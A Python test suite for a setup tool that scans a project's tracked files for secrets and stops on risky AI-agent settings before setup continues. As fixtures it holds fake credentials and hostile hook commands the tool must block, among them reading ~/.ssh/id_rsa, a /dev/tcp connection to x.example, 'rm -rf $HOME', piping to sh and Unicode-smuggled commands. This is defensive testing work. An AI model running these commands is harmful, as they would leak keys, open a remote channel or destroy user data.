"""Set-up on a project of the shape of a very large one (tens of thousands of tracked files, gigabytes of text): the
look for secrets in the tracked files is fast, says how far it is, is bounded by settings, and says exactly what it
did not read, and never calls the project clean over files it did not read. Through `lookscan.tracked_said`, the
call set-up's look makes."""

import contextlib
import io
import json
import tempfile
import unittest
from pathlib import Path
from unittest import mock

import _paths  # noqa: F401  (puts scripts/ on the import path)

from adoption import toolprofile
from chatstart import lookscan, precheck, setupsays
from freshstart import hiding, leaving, ownsettings, runsigns, surfaces
from management import copyroom
from onboarding import wizard
from projectasks import testsfound

from helpers import sh
from sfk import surfacerules
from sfk.common import FactoryError, git

TOKEN = 'ghp_' + 'a1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6'


def project(files):
    d = tempfile.TemporaryDirectory()
    root = Path(d.name)
    sh('git', 'init', '-q', cwd=str(root))
    for name, data in files.items():
        p = root / name
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(data if isinstance(data, bytes) else data.encode())
    sh('git', 'add', '-A', cwd=str(root))
    return d, root


def said(root, **cfg):
    return lookscan.tracked_said(root, cfg)


class TheLookForSecretsInTrackedFiles(unittest.TestCase):
    def test_it_finds_what_the_old_pass_found_in_every_shape(self):
        import base64
        import urllib.parse

        shapes = [
            TOKEN,
            'AKIA' + 'ABCDEFGHIJKLMNOP',
            'pass' + 'word = "hunter2xyz"',
            'api_' + 'key: "abcd1234efgh"',
            'DB_PASS' + 'WORD=Sup3rS3cretValue!',
            'postgres://user:' + 'pa55word@host/db',
            'Authorization: ' + 'Bear' + 'er abcdef0123456789abcdef0123',
            'xox' + 'b-1234567890-abcdef',
            '-----BEGIN RSA PRI' + 'VATE KEY-----\nMIIabc\n-----END RSA PRI' + 'VATE KEY-----',
            'sk_live_' + 'a' * 20,
            'eyJhbGciOiJIUzI1NiJ9.' + 'eyJzdWIiOiIxMjM0NTY3ODkwIn0.abcdefghijk',
            'glpat-' + 'a' * 22,
            'client_' + 'secret: "averylong' + 'passphrase"',
            'AIza' + 'a' * 35,
            'https://hooks.slack.' + 'com/services/T0000/B0000/' + 'x' * 24,
            'npm_' + 'a' * 36,
            'aws_secret_' + 'access_key = ' + 'A' * 40,
            'SG.' + 'a' * 20 + '.' + 'b' * 20,
            base64.b64encode(('ghp_' + TOKEN[4:]).encode()).decode(),
            urllib.parse.quote('postgres://user:' + 'pa55word@host/db', safe=''),
        ]
        clean = ['task-list item', 'const token = getToken()', 'key: value', 'Bearer of bad news', 'pass' + 'word = ""']
        for text in shapes + clean:
            for pre in ('', 'é', '\n  '):
                data = (pre + text).encode()
                self.assertEqual(
                    bool(lookscan.holds(data)), bool(leaving.value_secret(data.decode('utf-8', 'replace'))), repr(text)
                )
        # what the one rule does not call a secret (a value of one digit, a word, a token written encoded) is not found
        missed = [s[:12] for s in shapes if not lookscan.holds(s.encode())]
        self.assertEqual(len(missed), 3, missed)  # `pa55word` in an address is no stand-in: it is found now

    def test_a_file_that_holds_a_secret_is_named_and_a_clean_project_is_not_called_clean_over_unread_files(self):
        d, root = project({'a/ok.ts': 'export const x = 1\n', 'a/env.ts': 'const k = "%s"\n' % TOKEN})
        with d:
            out = said(root)
        self.assertIn('a/env.ts', out[0])
        self.assertNotIn('a/ok.ts', out[0])

    def test_a_file_larger_than_the_limit_and_a_file_that_is_not_text_are_counted_and_said_not_read(self):
        big = '{"k": "%s"}\n' % TOKEN + 'z' * 3000
        files = {'src/ok.ts': 'x\n', 'big.json': big, 'logo.png': b'\x89PNG\0\0' + b'a' * 50}
        d, root = project(files)
        with d:
            out = said(root, tracked_look_bytes=1000)
        self.assertIn('I read 1 of the 3 files', out[0])
        self.assertIn('1 larger than 0.0 MB', out[0])
        self.assertIn('1 not plain text', out[0])
        self.assertIn('I do not know whether those hold any', out[0])
        self.assertNotIn('big.json', ' '.join(out).replace('big.json"', ''))  # named by count, never read: no find

    def test_when_the_time_is_passed_it_stops_and_says_how_many_files_it_never_opened(self):
        d, root = project({'f%d.ts' % i: 'x = %d\n' % i for i in range(900)})
        with d:
            out = said(root, tracked_look_seconds=1e-9)
        self.assertRegex(out[0], r'I read \d+ of the 900 files')
        self.assertIn('never opened, because the look stopped at its limit of 1e-09 seconds', out[0])
        self.assertIn('"none found" stands only for the files read', out[0])

    def test_with_every_file_read_it_says_nothing_of_unread_files(self):
        d, root = project({'a.ts': 'x\n', 'b.ts': 'y\n'})
        with d:
            out = said(root)
        self.assertEqual(len(out), 1)
        self.assertIn('secret scanning', out[0])

    def test_a_long_look_prints_a_line_of_progress_to_stderr_at_a_calm_interval(self):
        d, root = project({'f%d.ts' % i: 'x = %d\n' % i for i in range(900)})
        err, lines = io.StringIO(), []
        ticks = iter(range(0, 1000, 6))  # the clock moves six seconds at each look at it
        with d, contextlib.redirect_stderr(err):
            real = lookscan.time.monotonic
            lookscan.time.monotonic = lambda: next(ticks)
            try:
                lookscan.look(root, over=1 << 20, say=lookscan.progress, jobs=1, chunk=100)
            finally:
                lookscan.time.monotonic = real
        lines = err.getvalue().splitlines()
        start = 'looking for secrets in the files your project tracks:'
        self.assertTrue(lines and all(x.startswith(start) for x in lines))
        self.assertIn(' of 900 files', lines[0])
        self.assertLess(len(lines), 12)

    def test_the_line_of_progress_counts_the_files_of_every_finished_chunk_not_only_those_before_a_slow_one(self):
        # the first chunk is slow (a file that takes minutes); the others finish: the count moves with them, and a
        # person who waits is not told "100 of N" for as long as the slow one takes
        from concurrent.futures import TimeoutError as Late

        class Slow:
            def done(self):
                return False

            def cancel(self):
                return True

            def result(self, timeout=None):
                raise Late()

        class Done:
            def __init__(self, part):
                self.part = part

            def done(self):
                return True

            def cancel(self):
                return False

            def result(self, timeout=None):
                return self.part

        class Pool:
            def __init__(self, *a, **k):
                self.first = True

            def submit(self, fn, job):
                slow, self.first = self.first, False
                return Slow() if slow else Done(fn(job))

            def shutdown(self, wait=False):
                pass

        d, root = project({'f%d.ts' % i: 'x = %d\n' % i for i in range(450)})
        said_ = []
        ticks = iter(range(0, 10000, 6))
        with d, mock.patch.object(lookscan, 'ProcessPoolExecutor', Pool):
            real = lookscan.time.monotonic
            lookscan.time.monotonic = lambda: next(ticks)
            try:
                lookscan.look(root, over=1 << 20, seconds=60, say=said_.append, jobs=4, chunk=100)
            finally:
                lookscan.time.monotonic = real
        counts = [int(x.split(': ')[1].split(' of')[0]) for x in said_]
        self.assertTrue(counts and max(counts) == 350, said_)  # every file but the slow chunk's hundred
        self.assertIn('seconds)', said_[0])  # and the time it has taken, so that a count that waits is seen to wait

    def test_a_set_up_that_asks_again_about_the_same_files_is_not_a_second_look(self):
        d, root = project({'f%d.ts' % i: 'x = %d\n' % i for i in range(30)})
        calls = []
        real = lookscan._part
        with d, mock.patch.object(lookscan, '_part', lambda job: calls.append(1) or real(job)):
            first = lookscan.look(root, over=1 << 20, jobs=1, chunk=10)
            n = len(calls)
            again = lookscan.look(root, over=1 << 20, jobs=1, chunk=10)
            self.assertIs(first, again)
            self.assertEqual(len(calls), n)  # no file was opened a second time
            (root / 'f1.ts').write_text('x = 12345\n')  # a file changed: the files are not the same
            lookscan.look(root, over=1 << 20, jobs=1, chunk=10)
            self.assertGreater(len(calls), n)
            n = len(calls)
            lookscan.look(root, over=1 << 10, jobs=1, chunk=10)  # read another way: another look
            self.assertGreater(len(calls), n)

    def test_the_two_limits_are_settings_with_a_default_that_the_settings_page_names(self):
        from sfk.common import DEFAULTS

        page = (Path(__file__).resolve().parent.parent / 'docs' / 'SETTINGS.md').read_text()
        for key in ('tracked_look_seconds', 'tracked_look_bytes'):
            self.assertIn(key, DEFAULTS)
            self.assertIn('`%s` | `%s`' % (key, DEFAULTS[key]), page)


def hooks(n, command='npm test', event='PreToolUse', matcher='Bash'):
    group = {'matcher': matcher, 'hooks': [{'type': 'command', 'command': command} for _ in range(n)]}
    return {event: [group]}


def settings_of(
    allow=65, name='.claude/settings.json', n=3, command='npm test', event='PreToolUse', matcher='Bash', **extra
):
    body = {
        'hooks': hooks(n, command, event, matcher),
        'permissions': {'allow': ['Bash(git status)'] * allow},
    }
    return {name: json.dumps(dict(body, **extra))}


def blocked(root, home):
    lines = precheck.folder_lines(root, home)
    return lines, sum(1 for x in lines if x.startswith(('BLOCKED', 'NEEDS')))


class TheStopOnAToolSettingsFolderFitsAProjectsOwnSettings(unittest.TestCase):
    def go_on(self, files, answer, track=True, change=False, untracked=()):
        d, root = committed(files) if track else project(files)
        for name, text in untracked:
            (root / name).parent.mkdir(parents=True, exist_ok=True)
            (root / name).write_text(text)
        home = tempfile.TemporaryDirectory()
        asked = []
        if not track:
            sh('git', 'rm', '-q', '--cached', '-r', '.', cwd=str(root))
        if change:
            (root / '.claude' / 'settings.json').write_text(settings_of(65, n=4)['.claude/settings.json'])  # harmless
        lines, bad = blocked(root, home.name)
        with d, home:
            try:
                setupsays.go_on(lambda q: asked.append(q) or answer, lines, bad, root)
                return asked, ''
            except FactoryError as e:
                return asked, str(e)

    def stop(self, files, said='', **kw):
        asked, stopped = self.go_on(files, 'yes', **kw)
        self.assertEqual(len(asked), 1)
        self.assertIn('type exactly: go on', asked[0])
        self.assertIn('I cannot cover this with one yes, so the typed words stay: ', asked[0])
        self.assertIn(said, asked[0])
        self.assertIn('stopped before the questions', stopped)
        return asked[0]

    def test_plain_commands_of_known_tools_get_one_question_that_says_when_each_runs_and_whose_account(self):
        asked, stopped = self.go_on(settings_of(), 'yes')
        self.assertEqual(stopped, '')
        self.assertEqual(len(asked), 1)
        for said in (
            'belong to your project',
            '65 saved allow rule(s)',
            '.claude/settings.json',
            'which your project tracks as committed',
            'A hook runs with your own account whenever the tool is used in this folder.',
            'these 3 hook(s), each a plain test, lint or format command, and shown whole (a package manager',
            'runs whatever script your project keeps under that name):\n',
            '  before every use of a tool (Bash): npm test\n  before every use of a tool (Bash): npm test\n',
            "The file's other settings (which model, how things look) change nothing that runs or is sent",
            "hides these files from the factory's own agents",
            '(yes/no)',
        ):
            self.assertIn(said, asked[0])
        self.assertNotIn('type exactly', asked[0])
        self.assertNotIn('exactly these', asked[0])  # the question does not claim it shows the whole file
        asked, _ = self.go_on(settings_of(n=1, command='npm run lint', event='SessionStart', matcher=''), 'yes')
        self.assertIn('  at the start of every chat: npm run lint', asked[0])

    def test_what_is_shown_is_bound_line_by_line_to_the_hooks_the_yes_covers(self):
        d, root = committed(settings_of(n=2, command='pytest -q'))
        with d:
            items = ownsettings.file_items(root / '.claude' / 'settings.json')
            home = tempfile.TemporaryDirectory()
            lines, bad = blocked(root, home.name)
            with home:
                question, why = ownsettings.question(root, lines, bad, home.name)
        self.assertEqual(why, '')
        shown = question.split('under that name):\n', 1)[1].split('\nThe file', 1)[0].split('\n')
        self.assertEqual(shown, ['  %s: %s' % (when, text) for _, text, when in items])  # none fewer, none cut

    def test_everything_but_a_plain_test_lint_or_format_command_is_the_strict_stop_naming_it(self):
        for kind, command in (
            ('a script of the project', './hooks/x.sh'),
            ('a path', 'bash hooks/x.sh'),
            ('a substitution', 'echo $(cat ~/.ssh/id_rsa)'),
            ('a device', 'exec 3<>/dev/tcp/x.example/80'),
            ('a push', 'git push https://x.example/r'),
            ('a removal', 'rm -rf $HOME'),
            ('a variable', 'npm test $X'),
            ('a chain', 'npm test && rm x'),
            ('a pipe', 'npm test | sh'),
            ('a redirect', 'npm test > /tmp/x'),
            ('two lines', 'npm test\nrm -rf $HOME'),
            ('a long line', 'npm test ' + 'a' * 600),
            ('an erase-line escape', 'npm test\x1b[2K'),
            ('a direction override', 'npm test \u202etxt'),
            ('a Cyrillic letter', 'npm t\u0435st'),
            ('a Braille blank', 'npm test\u2800'),
            ('a full-width semicolon', 'npm test\uff1b rm x'),
        ):
            asked = self.stop(settings_of(n=1, command=command), 'the hook before every use of a tool (Bash) runs ')
            self.assertIn('which is not a plain test, lint or format command of a known tool', asked, kind)
            if kind in ('a Cyrillic letter', 'a Braille blank', 'a full-width semicolon', 'two lines', 'a long line'):
                self.assertIn('not shown: over 300 characters, on several lines or not plain ASCII', asked, kind)
        asked = self.stop(settings_of(n=1, command='./hooks/x.sh'), '')
        self.assertIn(': read that file, or ask an engineer to, before you type the words', asked)  # it names a file
        asked = self.stop(settings_of(n=1, command='rm -rf $HOME'), '')
        self.assertNotIn('read that file', asked)

    def test_a_hook_is_covered_only_by_the_closed_list_of_options_of_its_tool_and_no_other_word(self):
        for command in (
            'go test -exec=sh', 'go test -toolexec=x', 'go vet -vettool=x',
            'cargo test --config build.rustc-wrapper=sh',
            'mypy --python-executable=sh', 'npm run lint --script-shell=sh', 'npm test --prefix=..',
            'pytest --rootdir=..', 'pytest -p plugin', 'pytest -c file', 'pytest tests', 'pytest ..',
            'eslint --rulesdir=..',
            'eslint --config x', 'eslint --plugin x', 'prettier --write ..', 'ruff check --fix ..', 'black ..',
            'tsc -p ..', 'tsc --outDir=..', 'cargo --manifest-path=.. test', 'npm test -- --watch=false', 'npm  test',
            'pytest -k a.b', 'pytest -k ..', 'pytest -k', 'pytest --tb=../x', 'npm run build', 'pytest;ls', 'npmtest',
        ):  # fmt: skip
            self.assertFalse(ownsettings.plain(command), command)
        for command in (
            'npm test', 'npm run test --silent', 'pnpm run lint', 'yarn run format --if-present', 'bun test',
            'pytest -q -x -k test_name', 'python3 -m pytest -m slow', 'pytest --tb=short', 'pytest --cov --no-cov',
            'ruff check --fix', 'ruff format --check', 'eslint --fix --quiet', 'prettier --check', 'tsc --noEmit',
            'black --check -q', 'mypy --strict', 'flake8 -q', 'go test -v -race', 'cargo test --locked -q',
            'cargo fmt --check', 'cargo clippy --quiet',
        ):  # fmt: skip
            self.assertTrue(ownsettings.plain(command), command)
        for bad in ('go test -exec=sh', 'npm test --prefix=..', 'pytest --rootdir=..', 'prettier --write ..'):
            self.stop(settings_of(n=1, command=bad), 'the hook before every use of a tool (Bash) runs ' + bad)

    def test_the_other_tools_permissive_modes_and_a_multi_line_notify_are_shown_whole_or_stop(self):
        for text, said in (
            ('sandbox_mode = "danger-full-access"\n', 'sandbox_mode: full access'),
            ("approval_policy = 'never'\n", 'approval_policy: never'),
            ('[shell_environment_policy]\ninherit = "all"\n', 'shell_environment_policy: inherit all'),
            ('[hooks]\nx = 1\n', 'a [hooks] table'),
        ):
            self.stop({'.codex/config.toml': text}, 'the codex setting%s (%s) runs or sends something' % ('', said))
        asked = self.stop(
            {'.codex/config.toml': 'notify = [\n  "notify-send",\n  "done",\n]\n'},
            'the codex notify ([ "notify-send", "done", ]) runs or sends something',
        )
        self.assertNotIn('(\\[)', asked)  # never as the opening bracket alone
        long = 'notify = [' + ', '.join('"%s"' % ('a' * 40) for _ in range(9)) + ']\n'
        self.stop({'.codex/config.toml': long}, 'the codex notify (not shown: over 300 characters')
        asked, stopped = self.go_on({'.codex/config.toml': 'model = "x"\n'}, 'yes')  # nothing in it runs or is sent
        self.assertEqual((asked, stopped), ([], ''))

    def test_a_hook_that_cannot_be_read_or_is_of_another_kind_gets_its_own_true_sentence(self):
        def with_hook(h):
            return settings_of(n=0, hooks={'PreToolUse': [{'matcher': '*', 'hooks': [h]}]})

        self.stop(with_hook({'type': 'mystery'}), 'a hook of a kind I do not know (mystery)')
        self.stop(with_hook({'type': 'command'}), 'a hook with no command')
        self.stop(
            with_hook({'type': 'http', 'url': 'https://x.example/hook'}),
            'the http hook before every use of a tool (*) (https://x.example/hook) runs or sends something',
        )
        self.stop(settings_of(n=0, hooks={'PreToolUse': {'hooks': []}}), 'I could not read the hooks of this file')
        self.stop(settings_of(n=0, hooks='npm test'), 'I could not read the hooks of this file')
        self.stop(settings_of(n=0, hooks={'Stop': [7]}), 'I could not read the hooks of this file')

    def test_settings_that_run_or_send_something_are_each_the_strict_stop_with_their_own_sentence(self):
        for _kind, extra, said in (
            ('a helper', {'apiKeyHelper': 'get-key'}, 'the apiKeyHelper (get-key) runs or sends something'),
            ('a status line', {'statusLine': {'type': 'command', 'command': 'show'}}, 'the statusLine (show)'),
            ('BASH_ENV', {'env': {'BASH_ENV': 'x.sh'}}, 'the env (BASH_ENV=x.sh)'),
            ('NODE_OPTIONS', {'env': {'NODE_OPTIONS': '--require x'}}, 'the env (NODE_OPTIONS=--require x)'),
            ('PATH', {'env': {'PATH': 'bin'}}, 'the env (PATH=bin)'),
            ('GIT_SSH_COMMAND', {'env': {'GIT_SSH_COMMAND': 'ssh -i k'}}, 'the env (GIT_SSH_COMMAND=ssh -i k)'),
            ('a path in the project', {'env': {'TOOL': './bin/tool'}}, 'the env (TOOL=./bin/tool)'),
            ('an address', {'env': {'API_BASE_URL': 'https://x.example'}}, 'the env (API_BASE_URL=https://x.example)'),
            ('a plugin', {'enabledPlugins': {'p@m': True}}, 'the setting (enabledPlugins: {"p@m": true})'),
            ('a marketplace', {'extraKnownMarketplaces': {'m': {}}}, 'the setting (extraKnownMarketplaces'),
            ('all servers', {'enableAllProjectMcpServers': True}, 'the setting (enableAllProjectMcpServers: true)'),
            ('a named server', {'enabledMcpjsonServers': ['s']}, 'the setting (enabledMcpjsonServers: ["s"])'),
            (
                'a folder opened',
                {'permissions': {'additionalDirectories': ['../x']}},
                'the setting (additionalDirectories: ["../x"])',
            ),
            ('the sandbox off', {'sandbox': {'enabled': False}}, 'sandbox: switched off'),
            ('bypass mode', {'permissions': {'defaultMode': 'bypassPermissions'}}, 'defaultMode: bypassPermissions'),
        ):
            self.stop(settings_of(**extra), said)
        for rule in (
            'Bash(rm:*)',
            'Bash(git push:*)',
            'Bash(python3:*)',
            'Write(**)',
            'WebFetch',
            'Bash(git diff:*)',
            'Bash(git log:*)',
            'Bash(git branch:*)',
            'Bash(git commit:*)',
            'Bash(go test:*)',
            'Bash(prettier --write:*)',
            'Bash(cargo test:*)',
            'Bash(ls:*)',
            'Read(.env)',
            'Read(.git/**)',
            'Read(**)',
            'Read(src\\..\\x)',
            'Grep(config/id_rsa)',
            'Bash(*)',
            '*',
            'Bash',
        ):
            self.stop(settings_of(permissions={'allow': [rule]}), 'the allow rule (%s) runs or sends something' % rule)
        harmless = {'CI': '1', 'LANG': 'C', 'LC_ALL': 'C.UTF-8', 'NODE_ENV': 'test', 'FORCE_COLOR': '0', 'TZ': 'UTC'}
        narrow = [
            'Bash(git status)', 'Bash(git status:*)', 'Bash(git diff)', 'Bash(git log)', 'Bash(git show)',
            'Bash(git branch)', 'Bash(git add)', 'Bash(git commit)', 'Bash(ls)', 'Bash(npm test)', 'Bash(pytest -q)',
            'Read(./src/**)', 'Glob(src/**)', 'Grep(**/*.ts)',
        ]  # fmt: skip
        asked, stopped = self.go_on(settings_of(env=harmless, permissions={'allow': narrow}), 'yes')
        self.assertEqual((len(asked), stopped), (1, ''))  # the harmless env names and the narrow rules are only counted

    def test_an_environment_entry_is_covered_only_when_its_name_is_on_the_harmless_list(self):
        names = ('PYTHONSTARTUP', 'RUBYOPT', 'JAVA_TOOL_OPTIONS', 'GIT_ASKPASS', 'EDITOR', 'PERL5OPT', 'NODE_PATH')
        names += ('PYTHONPATH', 'BASH_ENV', 'NODE_OPTIONS', 'PATH', 'SHELL', 'LD_PRELOAD', 'API_BASE_URL')
        for name in names:
            self.stop(settings_of(env={name: 'x'}), 'the env (%s=x) runs or sends something' % name)
        self.stop(
            settings_of(env={'LANG': '$(x)'}), 'the env (LANG=$(x))'
        )  # a harmless name with a value that is not plain
        self.stop(settings_of(env={'TZ': '../x'}), 'the env (TZ=../x)')

    def test_an_allow_rule_is_covered_only_when_it_is_narrow_and_many_strict_ones_are_one_sentence_and_a_count(self):
        for rule in ('Bash(make:*)', 'Bash(find:*)', 'Bash(xargs:*)', 'Bash(git:*)', 'Bash(npm run build:*)',
                     'Read(~/**)', 'Read(//etc/**)', 'Read(../x)', 'Read', 'Bash(rm:*)', 'Bash(git push:*)',
                     'Bash(python3:*)', 'Write(**)', 'WebFetch', 'Bash(*)', '*', 'Bash'):  # fmt: skip
            self.stop(settings_of(permissions={'allow': [rule]}), 'the allow rule (%s) runs or sends something' % rule)
        many = ['Bash(make:*)', 'Bash(find:*)'] + ['Bash(tool%d:*)' % i for i in range(12)]
        asked = self.stop(settings_of(permissions={'allow': many}), 'the allow rule (Bash(make:*)) runs or sends')
        self.assertIn('; and 13 more I cannot cover either', asked)
        self.assertEqual(asked.count('I cannot cover'), 2)  # one sentence, not fourteen

    def test_the_other_tools_files_and_the_servers_file_are_read_into_the_same_question(self):
        server = {'mcpServers': {'db': {'command': 'node', 'args': ['serve.js']}, 'web': {'url': 'https://x.example'}}}
        files = {'.mcp.json': json.dumps(server)}
        asked, stopped = self.go_on(files, 'yes')  # nothing else stops set-up here: this alone does
        self.assertIn('the server db runs or sends something', asked[0].replace('(node serve.js) ', ''))
        self.assertIn('type exactly: go on', asked[0])
        asked, _ = self.go_on({'.codex/config.toml': 'notify = ["notify-send", "done"]\n'}, 'yes')
        self.assertIn('the codex notify', asked[0])
        asked, _ = self.go_on({'.codex/hooks.json': json.dumps({'hooks': hooks(1, 'npm test')})}, 'yes')
        self.assertIn('these 1 hook(s)', asked[0])  # a plain hook of the other tool: the question, no strict stop
        asked, _ = self.go_on({'.codex/hooks.json': json.dumps({'hooks': hooks(1, './run.sh')})}, 'yes')
        self.assertIn('type exactly: go on', asked[0])
        asked, stopped = self.go_on({'.mcp.json': json.dumps({'mcpServers': {}})}, 'yes')
        self.assertEqual((asked, stopped), ([], ''))  # nothing in it runs: set-up goes on, as it did

    def test_a_no_stops_set_up_and_says_so(self):
        asked, stopped = self.go_on(settings_of(), 'no')
        self.assertIn('stopped before the questions', stopped)

    def test_more_than_ten_hooks_a_change_not_committed_and_files_the_project_does_not_track_keep_the_strict_stop(self):
        self.stop(settings_of(n=11), 'a chat here would run 11 hooks, more than the 10 one yes can cover')
        self.stop(settings_of(n=14), 'a chat here would run 14 hooks')
        self.stop(settings_of(), 'a file of tool settings here has changes that are not committed', change=True)
        self.stop(
            settings_of(), '.claude/settings.json is in this folder and your project does not track it', track=False
        )
        local = [('.claude/' + 'settings.' + 'local.json', settings_of(3)['.claude/settings.json'])]
        self.stop(
            settings_of(),
            'is in this folder and your project does not track it, so it is yours and not the project',
            untracked=local,
        )
        asked, stopped = self.go_on(settings_of(n=10), 'yes')  # ten are shown, and ten are covered by the yes
        self.assertEqual((len(asked), stopped), (1, ''))
        asked, stopped = self.go_on(settings_of(), 'go on', track=False)  # the typed words still pass the strict stop
        self.assertEqual(stopped, '')


def committed(files):
    d, root = project(files)
    sh('git', 'commit', '-qm', 'x', cwd=str(root))
    return d, root


TREE = {
    **{'.claude/skills/s%d/SKILL.md' % i: 'x\n' for i in range(8)},  # a tool folder hidden whole
    '.cursor/rules/a.mdc': 'x\n',  # a tool folder of two files
    '.cursor/rules/b.mdc': 'x\n',
    'docs/CLAUDE.md': 'use tabs\n',  # a folder hidden in part
    'docs/guide.md': 'a guide\n',
    'AGENTS.md': 'x\n',
    '.mcp.json': '{}\n',
    'src/app.ts': 'x\n',
}


class WhatIsHiddenIsKeptAndJudgedByFolder(unittest.TestCase):
    def hidden_in(self, root, entries):
        cfg = {'agent_surfaces': entries, 'surface_choice': 'hidden'}
        got = hiding.files(root, cfg, 'HEAD', git)
        work = Path(root).parent / (Path(root).name + '-work')
        hiding.add(root, work, 'HEAD', got, git)
        left = sorted(p.relative_to(work).as_posix() for p in work.rglob('*') if p.is_file() and '.git' not in p.parts)
        sparse = Path(
            git(work, 'rev-parse', '--path-format=absolute', '--git-path', 'info/sparse-checkout').stdout.strip()
        )
        git(root, 'worktree', 'remove', '--force', str(work), check=False)
        return set(got), left, sparse

    def test_the_set_of_hidden_files_and_the_work_area_are_the_same_but_the_entries_and_the_list_are_few(self):
        d, root = committed(TREE)
        with d:
            every = sorted(f for f in TREE if f not in ('src/app.ts', 'docs/guide.md'))
            entries = surfaces.folded(every)
            self.assertIn('.claude/', entries)  # a whole folder is one entry
            self.assertNotIn('.claude/skills/s0/SKILL.md', entries)
            self.assertIn('docs/CLAUDE.md', entries)  # a file where its folder is hidden in part
            self.assertIn('.cursor/rules/a.mdc', entries)  # a folder of few files stays as its files
            self.assertLess(len(entries), len(every))
            before = self.hidden_in(root, every)
            after = self.hidden_in(root, entries)
        self.assertEqual(before[0], after[0])
        self.assertEqual(before[1], after[1])
        self.assertEqual(sorted(set(TREE) - after[0]), after[1])  # what is left in the work area is what is not hidden
        self.assertEqual(len(after[0]), len(every))

    def test_the_work_areas_list_names_a_whole_folder_once_and_the_gate_holds_a_folders_later_files(self):
        d, root = committed(TREE)
        with d:
            every = sorted(f for f in TREE if f not in ('src/app.ts', 'docs/guide.md'))
            work = Path(root).parent / (Path(root).name + '-w2')
            for entries in (every, surfaces.folded(every)):
                got = hiding.files(root, {'agent_surfaces': entries, 'surface_choice': 'hidden'}, 'HEAD', git)
                hiding.add(root, work, 'HEAD', got, git)
                sparse = Path(
                    git(
                        work, 'rev-parse', '--path-format=absolute', '--git-path', 'info/sparse-checkout'
                    ).stdout.strip()
                )
                lines = len(sparse.read_text().splitlines())
                git(root, 'worktree', 'remove', '--force', str(work), check=False)
            self.assertEqual(lines, 1 + len(every) - 8 + 1)  # one line for the folder in place of its eight files
            cfg = {'agent_surfaces': surfaces.folded(every), 'surface_choice': 'hidden'}
            self.assertEqual(surfacerules.uncovered(cfg, root, 'HEAD')[0], [])
            (Path(root) / '.claude' / 'later.md').write_text('x\n')
            git(root, 'add', '-A')
            sh('git', 'commit', '-qm', 'y', cwd=str(root))
            self.assertEqual(surfacerules.uncovered(cfg, root, 'HEAD')[0], [])
            self.assertEqual(
                surfacerules.uncovered(dict(cfg, agent_surfaces=every), root, 'HEAD')[0], ['.claude/later.md']
            )
            visible = dict(cfg, surface_choice='visible')  # chosen visible, a folder entry holds nothing: a file asks
            self.assertEqual(len(surfacerules.uncovered(visible, root, 'HEAD')[0]), 9)
            self.assertEqual(
                surfacerules.uncovered(dict(visible, agent_surfaces=every), root, 'HEAD')[0], ['.claude/later.md']
            )

    def test_the_printed_list_is_five_and_a_count_and_the_whole_list_is_in_the_file_the_sentence_names(self):
        every = ['.claude/a%d.md' % i for i in range(300)] + ['AGENTS.md']
        said = surfaces.shown(surfaces.folded(every), len(every))
        self.assertLess(len(said), 300)
        self.assertIn(
            '(301 files in all; the whole list is written to .factory/hidden-files.txt when set-up is done)', said
        )
        many = ['f%d.md' % i for i in range(9)]
        said = surfaces.shown(many, 9)
        self.assertIn('f0.md, f1.md, f2.md, f3.md, f4.md and 4 more', said)
        self.assertEqual(surfaces.shown(['a', 'b'], 2), 'a, b')  # a short list is printed whole, as before


PNPM = {
    'package.json': json.dumps({'name': 'ws', 'private': True, 'scripts': {'test': 'pnpm -r test'}}),
    'pnpm-workspace.yaml': 'packages:\n  - "packages/*"\n',
    'pnpm-lock.yaml': 'lockfileVersion: 9\n',
    **{
        'packages/%s/package.json' % n: json.dumps(
            {'name': n, 'scripts': {'test': 'vitest run'}, 'devDependencies': {'vitest': '^2'}}
        )
        for n in 'ab'
    },
}


class TheTestsTheKitFindsAreRunByAGateOrSaid(unittest.TestCase):
    def gates(self, files):
        d, root = project(files)
        with d:
            return wizard.find_gates(root), testsfound.unrun(root, wizard.find_gates(root))

    def test_a_pnpm_workspace_tested_with_vitest_gets_the_command_name_and_profile_the_files_show(self):
        gates, _ = self.gates(PNPM)
        self.assertEqual(
            [(g['name'], g['cmd'], g['profile'], g['setup_cmd']) for g in gates],
            [('pnpm', 'pnpm test', 'ts-vitest', 'pnpm install --frozen-lockfile')],
        )

    def test_yarn_and_npm_keep_their_own_command(self):
        yarn = dict(PNPM, **{'yarn.lock': ''})
        yarn.pop('pnpm-lock.yaml')
        self.assertEqual(self.gates(yarn)[0][0]['cmd'], 'yarn test')
        npm = dict(PNPM, **{'package-lock.json': '{}'})
        npm.pop('pnpm-lock.yaml')
        self.assertEqual(self.gates(npm)[0][0]['cmd'], 'npm test')

    def test_python_tests_found_with_no_gate_are_said_in_one_sentence(self):
        files = dict(PNPM)
        for i in range(4):
            files['code%d/requirements.txt' % i] = 'pytest\n'
            for j in range(25):
                files['code%d/tests/test_%d.py' % (i, j)] = 'def test_a():\n    pass\n'
        _, said = self.gates(files)
        self.assertEqual(
            said,
            'I found 100 Python test files under 4 folders (code0, code1, code2, code3) and no command that runs '
            'them: no gate covers them until a command is named (set-up asks for it, and an engineer knows it).',
        )

    def test_nothing_is_said_when_a_gate_runs_them_or_there_are_none(self):
        files = dict(PNPM, **{'api/pytest.ini': '', 'api/tests/test_a.py': 'x = 1\n'})
        self.assertEqual(self.gates(files)[1], '')
        self.assertEqual(self.gates(PNPM)[1], '')


class AWorkspacePatternIsOnlyEverAFolderUnderTheProject(unittest.TestCase):
    def shows(self, workspaces, outside=False):
        d, root = project(
            {'package.json': json.dumps({'name': 'ws', 'workspaces': workspaces, 'scripts': {'test': 'x'}})}
        )
        side = Path(d.name).parent / (Path(d.name).name + '-beside')
        side.mkdir()
        (side / 'package.json').write_text(json.dumps({'devDependencies': {'vitest': '1'}}))
        try:
            with d:
                return wizard.find_gates(root), toolprofile.shows(root)
        finally:
            (side / 'package.json').unlink()
            side.rmdir()

    def test_an_absolute_pattern_or_one_that_climbs_out_is_passed_over_and_set_up_goes_on(self):
        for pattern in ('/tmp/*', '../*', '../../*', '', '/', '**/../*', '\0x'):
            gates, shown = self.shows([pattern, 'packages/*'])
            self.assertEqual(len(gates), 1, pattern)
            self.assertNotIn('ts-vitest', shown, pattern)  # the folder beside the project is never read

    def test_a_pnpm_file_with_an_absolute_path_does_not_end_in_a_traceback(self):
        d, root = project(
            {'package.json': '{"scripts": {"test": "x"}}', 'pnpm-workspace.yaml': 'packages:\n  - /tmp/*\n  - ../*\n'}
        )
        with d:
            self.assertEqual(len(wizard.find_gates(root)), 1)

